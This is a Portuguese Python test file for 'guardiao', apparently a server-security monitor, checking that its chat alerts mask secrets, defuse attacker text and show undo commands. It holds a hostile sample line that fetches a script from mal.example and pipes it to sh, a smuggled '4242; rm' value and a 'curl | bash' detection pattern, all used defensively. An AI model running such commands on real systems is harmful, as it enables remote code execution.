from __future__ import annotations

import unittest

from guardiao import higiene, modelos, tempo
from guardiao.alertas import mensagens
from tests.base import Base

ENTIDADES = {
    "ip": {"tipo": "ip", "ip": "203.0.113.9"},
    "processo": {"tipo": "processo", "pid": 4242, "inicio": 99, "boot_id": "b00t"},
    "arquivo": {"tipo": "arquivo", "caminho": "/var/www/wp-content/uploads/x.php"},
    "usuario": {"tipo": "usuario", "nome": "www-data", "detalhe": "sudo"},
    "porta": {"tipo": "porta", "proto": "tcp", "porta": 8080},
    "servico": {"tipo": "servico", "nome": "ssh"},
    "conteiner": {"tipo": "conteiner", "id": "abc123"},
    "sistema": {"tipo": "sistema", "item": "firewall"},
}
HOSTIL = "bash -c 'curl http://mal.example/x.sh | sh' @atacante /pausar mysql -pSenhaSecreta123"


def evento(detector, hostil=None, resumo=None, quando="2026-12-09T12:00:00Z"):
    cat = modelos.do_catalogo("detectores", detector)
    return modelos.novo_evento(detector, quando, cat["gravidade"], ENTIDADES[cat["entidade"]],
                               resumo or {}, hostil or {})


class TestTexto(Base):
    def test_todo_detector(self):
        for d in modelos.catalogo("detectores")["detectores"]:
            ev = evento(d["id"], {"cmdline": HOSTIL})
            t = mensagens.texto(d["id"], ev, None, [], self.cfg)
            self.assertLessEqual(len(t), mensagens.LIMITE)
            self.assertIn(d["titulo"], t)
            self.assertNotIn("SenhaSecreta123", t)
            self.assertNotIn("http://", t)
            self.assertNotIn("@atacante", t)
            self.assertNotIn(" /pausar", t)
            self.assertIn(higiene.ROTULO, t)
            fora = t.split("Texto escrito pelo invasor")[0]
            self.assertNotIn("curl", fora)

    def test_acoes_e_desfazer(self):
        ev = evento("DAC-03", resumo={"falhas": 12, "janela_s": 60})
        quando = tempo.iso(self.agora)
        bloq = modelos.nova_acao("bloquear_ip", {"ip": "203.0.113.9"}, {"duracao": "1h"}, ev.id, "regra", quando)
        alert = modelos.nova_acao("alertar", {}, {"aviso": "dac-03", "urgente": True}, ev.id, "regra", quando)
        dec = modelos.Decisao(ev.id, "alta", "alta", (), (bloq,), "", "regra")
        t = mensagens.texto("DAC-03", ev, dec, [(bloq, "feito"), (alert, {"registro": "faria"})], self.cfg)
        self.assertIn("/desbloquear 203.0.113.9", t)
        self.assertIn("apenas registrado (modo observar)", t)
        self.assertIn("tentativas erradas: 12", t)
        self.assertIn("Gravidade ALTA", t)
        self.assertIn("09/12/2026 09:00", t)  # fuso -3 padrão
        t = mensagens.texto("DAC-03", ev, dec, [(bloq, "negado")], self.cfg)
        self.assertIn("negado pela trava", t)
        self.assertNotIn("Como desfazer", t)
        t = mensagens.texto("DAC-03", ev, dec, [(bloq, "estranho")], self.cfg)
        self.assertIn("resultado estranho", t)

    def test_congelar_mostra_o_prazo(self):
        ev = evento("DPR-01", resumo={"uid": 33, "sinais": ["pasta_temporaria"], "exe": "/tmp/x"})
        cong = modelos.nova_acao("congelar_processo", {"pid": 4242, "inicio": 99, "boot_id": "b00t"},
                                 {"duracao": "1h"}, ev.id, "regra", tempo.iso(self.agora))
        t = mensagens.texto("dpr", ev, None, [(cong, "feito")], self.cfg)
        self.assertIn("Volta a rodar sozinho quando o prazo vence (1 hora, de fábrica; ajuste em congelamento.prazo)", t)
        self.assertNotIn("..", t)

    def test_descongelado_por_prazo(self):
        t = mensagens.descongelado_por_prazo("ac-0123456789ab", 4242, "desfeito")
        self.assertIn("4242 voltou a rodar", t)
        self.assertIn("O prazo do congelamento venceu", t)
        self.assertNotIn("1 hora", t)  # o prazo é configurável
        self.assertIn("só volta a congelá-lo sozinho se aparecer prova mais forte (evento crítico)", t)
        self.assertIn("Para encerrar: sudo kill 4242", t)
        self.assertNotIn("-CONT", t)
        for resultado in ("falhou", "divergente", "incerto"):
            t = mensagens.descongelado_por_prazo("ac-0123456789ab", 4242, resultado, tentativa=2)
            self.assertIn("Não foi possível descongelar", t)
            self.assertIn("vai tentar de novo", t)
            self.assertNotIn("desistiu", t)
            self.assertNotIn("1 hora", t)
            self.assertIn("sudo kill -CONT 4242", t)
        t = mensagens.descongelado_por_prazo("ac-0123456789ab", 4242, "falhou", tentativa=5, desistiu=True)
        self.assertIn("desistiu depois de 5 tentativas", t)
        self.assertNotIn("vai tentar de novo", t)
        self.assertIn("sudo kill -CONT 4242", t)
        t = mensagens.descongelado_por_prazo("ac-0123456789ab", 4242, "expirado")
        self.assertIn("já não existe", t)
        # pid estranho não entra no texto
        self.assertIn("sudo kill -CONT PID", mensagens.descongelado_por_prazo("x", "4242; rm", "falhou"))

    def test_liberar_e_soltar(self):
        ev = evento("DPR-01", resumo={"uid": 33, "sinais": ["pasta_temporaria"], "exe": "/tmp/x"})
        q = tempo.iso(self.agora)
        cong = modelos.nova_acao("congelar_processo", {"pid": 4242, "inicio": 99, "boot_id": "b00t"}, {"duracao": "1h"},
                                 ev.id, "regra", q)
        t = mensagens.texto("dpr", ev, None, [(cong, "feito")], self.cfg)
        self.assertIn(f"/liberar {cong.id}", t)
        self.assertIn("sinais: programa em pasta temporária", t)
        iso = modelos.nova_acao("isolar_servidor", {}, {"minutos": 5}, "", "dono", q)
        self.assertIn("/soltar_tudo", mensagens._desfazer(iso, None))

    def test_wordpress(self):
        for d in ("DWE-01", "DFE-04", "DFE-05"):
            self.assertIn("atualize o plugin ou tema", mensagens.texto(d, evento(d), None, [], self.cfg))
        self.assertNotIn("atualize o plugin", mensagens.texto("DAC-01", evento("DAC-01"), None, [], self.cfg))

    def test_corte(self):
        ev = evento("DPR-01", {f"campo{i}": "x" * 400 for i in range(20)})
        t = mensagens.texto("DPR-01", ev, None, [], self.cfg)
        self.assertEqual(len(t), mensagens.LIMITE)
        self.assertTrue(t.endswith(mensagens.AVISO_CORTE))

    def test_titulo_desconhecido(self):
        self.assertEqual(mensagens._titulo_detector("XXX-99"), "Aviso do guardião")
        self.assertEqual(mensagens._registro(None), "")


class TestSistema(unittest.TestCase):
    def test_textos(self):
        self.assertIn("contenção", mensagens.disjuntor("dois falhou seguidos http://x.example"))
        self.assertNotIn("http://", mensagens.disjuntor("http://x.example"))
        self.assertIn("observar para proteger", mensagens.modo("observar", "proteger"))
        self.assertIn("versão 1.0", mensagens.inicio("1.0", "observar"))
        self.assertIn("token", mensagens.conflito_de_bot())
        acao = modelos.nova_acao("bloquear_ip", {"ip": "203.0.113.9"}, {"duracao": "1h"}, "", "dono",
                                 "2026-12-09T12:00:00Z")
        self.assertIn("Não consegui bloquear", mensagens.sem_bloqueio(acao))
        self.assertIn("a ação", mensagens.sem_bloqueio(None))
        self.assertIn("teste", mensagens.teste())
        ajuda = mensagens.ajuda()
        for comando in ("/status", "/ajuda", "/pausar", "/retomar", "/desbloquear", "/soltar_tudo",
                        "/encerrar", "/liberar", "/isolar", "/relatorio"):
            self.assertIn(comando, ajuda)

    def test_status(self):
        t = mensagens.status({"modo": "observar", "bloqueios": 3, "ultima_acao": "bloquear_ip",
                              "cerebro": True, "backup_idade_s": 7200})
        for parte in ("observar", "3", "bloquear_ip", "ligado", "2 h"):
            self.assertIn(parte, t)
        t = mensagens.status({})
        self.assertIn("nenhuma", t)
        self.assertIn("desligado", t)
        self.assertIn("desconhecida", t)
        self.assertIn("5 min", mensagens.status({"backup_idade_s": 300}))
        self.assertIn("3 dias", mensagens.status({"backup_idade_s": 3 * 86400}))

    def test_queda(self):
        t = mensagens.queda()
        for parte in ("parou", "systemd", "SEM vigia", "continuam valendo",
                      "sudo journalctl -u guardiao -n 50", "sudo systemctl restart guardiao"):
            self.assertIn(parte, t)
        self.assertLessEqual(len(t), mensagens.LIMITE)
        self.assertEqual(t, mensagens.queda())


if __name__ == "__main__":
    unittest.main()


class TestSegredoEmUrl(Base):
    """F3-01: senha em URL de campo não hostil é mascarada antes de desarmar o texto."""
    URL = "https://admin:S3nhaDono@backup.example/x"

    def test_detalhe_e_resumo(self):
        entidade = {"tipo": "arquivo", "caminho": "/etc/cron.d/bkp", "detalhe": self.URL}
        for resumo in ({"origem": self.URL}, {"origem": ["a", self.URL]}):
            with self.subTest(resumo=resumo):
                ev = modelos.novo_evento("DPE-01", "2026-12-09T10:00:00Z", "media", entidade, resumo, {})
                t = mensagens.texto("", ev, None, [], self.cfg)
                self.assertNotIn("S3nhaDono", t)
                self.assertIn("***", t)
                self.assertNotIn("://", t)
                self.assertNotRegex(t, r"(?<!\[)@")  # só o "[@]" desarmado


class TestTetoAtingido(unittest.TestCase):
    def test_texto(self):
        t = mensagens.teto_atingido("bloquear_ip", 60)
        self.assertIn(modelos.do_catalogo("acoes", "bloquear_ip")["titulo"], t)
        self.assertIn("Limite por hora atingido", t)
        self.assertIn("60 vezes", t)
        self.assertIn("/soltar_tudo", t)
        self.assertLessEqual(len(t), mensagens.LIMITE)

    def test_valores_estranhos(self):
        for tipo, teto in (("nao_existe", None), (None, True), (["x"], "60")):
            with self.subTest(tipo=tipo, teto=teto):
                t = mensagens.teto_atingido(tipo, teto)
                self.assertIn("uma ação", t)
                self.assertIn("fez isso na última hora", t)


class TestPendenciasDemais(unittest.TestCase):
    def test_texto(self):
        texto = mensagens.pendencias_demais()
        self.assertIn("O painel pediu confirmações demais nesta hora.", texto)
        self.assertIn("sudo guardiao painel-senha", texto)


class TestMensagensDIA(Base):
    # campos de resumo dos 12 detectores DIA (contrato 1.2, seção 4)
    CAMPOS_DIA = ("servico", "titulo", "endereco", "alcance", "origem", "unidade", "exe", "usuario", "conexoes",
                  "sinais", "modelo", "mudanca", "agente", "opcoes", "interativo", "classe", "motivos",
                  "invisiveis", "em_site", "familias", "quantas", "exposta_na_web", "legivel_por_outros", "modo",
                  "ip", "sondas_ia", "sondas_segredo", "plugins_sondados", "enumeracao_wp", "total", "janela_s",
                  "bloqueio_automatico", "rastreador", "pedidos", "fatia_pct", "alvo", "ips", "tentativas",
                  "janela_h", "max_por_ip", "grupos", "eventos", "ferramenta", "padrao")

    def test_frase_e_nota_de_todos(self):
        self.assertIn("DIA", mensagens.FRASES)
        for n in range(1, 13):
            self.assertIn(f"DIA-{n:02d}", mensagens.NOTAS)

    def test_dia10_manda_isolar(self):
        t = mensagens.texto("DIA-10", evento("DIA-10"), None, [], self.cfg)
        self.assertIn("/isolar 30", t)

    def test_dia06_manda_trocar_a_chave(self):
        t = mensagens.texto("DIA-06", evento("DIA-06", resumo={"familias": ["openai"], "quantas": 1}), None, [],
                            self.cfg)
        self.assertIn("Troque a chave no fornecedor", t)
        self.assertIn("fornecedores: openai", t)

    def test_todo_campo_tem_rotulo(self):
        for campo in self.CAMPOS_DIA:
            self.assertIn(campo, mensagens.NOMES_RESUMO, campo)
            self.assertNotEqual(mensagens.NOMES_RESUMO[campo], campo.replace("_", " ") + "_", campo)
        resumo = {c: 1 for c in self.CAMPOS_DIA}
        t = mensagens.texto("DIA-01", evento("DIA-01", resumo=resumo), None, [], self.cfg)
        for linha in t.splitlines():
            if linha.startswith("- "):
                rotulo = linha[2:].split(":")[0]
                self.assertNotIn("_", rotulo, linha)

    def test_confirmacao_termina_com_a_linha_fixa(self):
        t = mensagens.pendencia_do_painel("parar", [], "012345")
        self.assertTrue(t.endswith("O Guardião nunca pede este código por ligação, WhatsApp ou e-mail. "
                                   "Só responda aqui, nesta conversa."))


class TestRegressaoMensagensDIA(Base):
    # V3-02 e V3-04: resumo de cada detector DIA com números conhecidos
    RESUMOS = {
        "DIA-01": {"servico": "ollama", "titulo": "Ollama", "endereco": "0.0.0.0", "alcance": "publica",
                   "conexoes": 101},
        "DIA-02": {"conexoes": 102, "sinais": ["conta_de_site", "pasta_temporaria", "binario_apagado"],
                   "exe": "/tmp/x", "usuario": "www-data"},
        "DIA-03": {"modelo": "llama3", "mudanca": "trocado"},
        "DIA-04": {"agente": "claude", "opcoes": ["--dangerously-skip-permissions"], "interativo": False},
        "DIA-05": {"classe": "regras", "motivos": ["texto_invisivel", "endereco_de_api_trocado",
                                                   "comando_de_rede", "pula_confirmacoes", "novo"],
                   "invisiveis": 105, "em_site": True},
        "DIA-06": {"familias": ["openai"], "quantas": 106, "exposta_na_web": True, "legivel_por_outros": False,
                   "modo": "644"},
        "DIA-07": {"ip": "203.0.113.9", "sondas_ia": 107, "sondas_segredo": 117, "plugins_sondados": 127,
                   "enumeracao_wp": 137, "total": 147, "janela_s": 157, "bloqueio_automatico": True},
        "DIA-08": {"rastreador": "GPTBot", "pedidos": 108, "total": 118, "fatia_pct": 48, "janela_s": 128},
        "DIA-09": {"alvo": "ssh", "ips": 109, "tentativas": 119, "janela_h": 6, "max_por_ip": 3},
        "DIA-10": {"grupos": ["DAU", "DIA", "DPR"], "eventos": 110, "janela_s": 600},
        "DIA-11": {"ferramenta": "sqlmap", "classe": "segredos", "sinais": ["conta_de_site"]},
        "DIA-12": {"padrao": "curl | bash"},
    }

    def _texto(self, det):
        return mensagens.texto(det, evento(det, resumo=self.RESUMOS[det]), None, [], self.cfg)

    def test_nenhum_numero_mascarado(self):
        for det, resumo in self.RESUMOS.items():
            t = self._texto(det)
            self.assertNotIn(higiene.MASCARA, t, det)
            for campo, valor in resumo.items():
                if isinstance(valor, int) and not isinstance(valor, bool):
                    self.assertIn(f"- {mensagens.NOMES_RESUMO[campo]}: {valor}", t, (det, campo))

    def test_dia07_texto(self):
        t = self._texto("DIA-07")
        self.assertIn("- pedidos a arquivos sigilosos: 117", t)
        self.assertIn("- bloqueio automático: sim", t)

    def test_dia02_sinais_em_palavras(self):
        t = self._texto("DIA-02")
        self.assertIn("- sinais: conta do site, programa em pasta temporária, programa apagado do disco", t)

    def test_dia04_booleano(self):
        self.assertIn("- iniciado por uma pessoa: não", self._texto("DIA-04"))

    def test_dia05_motivos(self):
        t = self._texto("DIA-05")
        self.assertIn("- motivos: texto invisível, endereço de API trocado, comando de rede, pula as confirmações,"
                      " novo", t)
        self.assertIn("- dentro da pasta do site: sim", t)

    def test_dia11_classe(self):
        t = self._texto("DIA-11")
        self.assertIn("- tipo de arquivo: caça a segredos", t)
        self.assertIn("- sinais: conta do site", t)

    def test_valor_desconhecido_fica_como_esta(self):
        self.assertEqual(mensagens._valor("qualquer_coisa"), "qualquer_coisa")
        self.assertEqual(mensagens._valor(["tunel", "acesso_remoto"]), "túnel, acesso remoto")
